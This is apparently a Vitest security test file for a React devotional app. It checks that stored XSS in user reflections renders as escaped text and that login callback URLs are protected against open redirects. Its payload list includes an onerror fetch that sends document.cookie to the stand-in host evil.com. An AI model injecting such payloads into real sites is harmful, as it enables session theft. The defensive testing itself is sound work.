/** A03 XSS armazenado e open redirect. */
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { DevotionalItem } from "@/components/molecules/devotional-item";
import { safeCallback } from "@/lib/safe-redirect";
import { saveTodayDevotional, getOverview } from "@/lib/services/devotionals";
import { makeDisciple, makeLeader } from "./helpers";

const payloads = [
  `<script>alert(document.cookie)</script>`,
  `<img src=x onerror="fetch('//evil.com?c='+document.cookie)">`,
  `"><svg onload=alert(1)>`,
];

describe("XSS armazenado", () => {
  it.each(payloads)("reflexão maliciosa é exibida como texto, não executada: %s", async (payload) => {
    const { inviteCode } = await makeLeader();
    const d = await makeDisciple(inviteCode);
    await saveTodayDevotional(d.id, { done: true, passage: payload.slice(0, 100), reflection: `Texto ${payload}` });
    const { today } = await getOverview(d.id);

    const html = renderToStaticMarkup(<DevotionalItem devotional={today!} />);
    expect(html).not.toContain(payload); // payload não aparece cru no HTML
    expect(html).not.toMatch(/<script|<img|<svg onload/i); // só o <svg> do ícone é permitido
    expect(html).toContain("&lt;");
  });
});

describe("Open redirect no login", () => {
  it.each([
    ["/lider", "/lider"],
    ["/discipulo/oracao", "/discipulo/oracao"],
    ["https://evil.com", "/"],
    ["//evil.com", "/"],
    ["/\\evil.com", "/"],
    ["javascript:alert(1)", "/"],
    [null, "/"],
  ])("callbackUrl %s → %s", (input, expected) => {
    expect(safeCallback(input)).toBe(expected);
  });
});
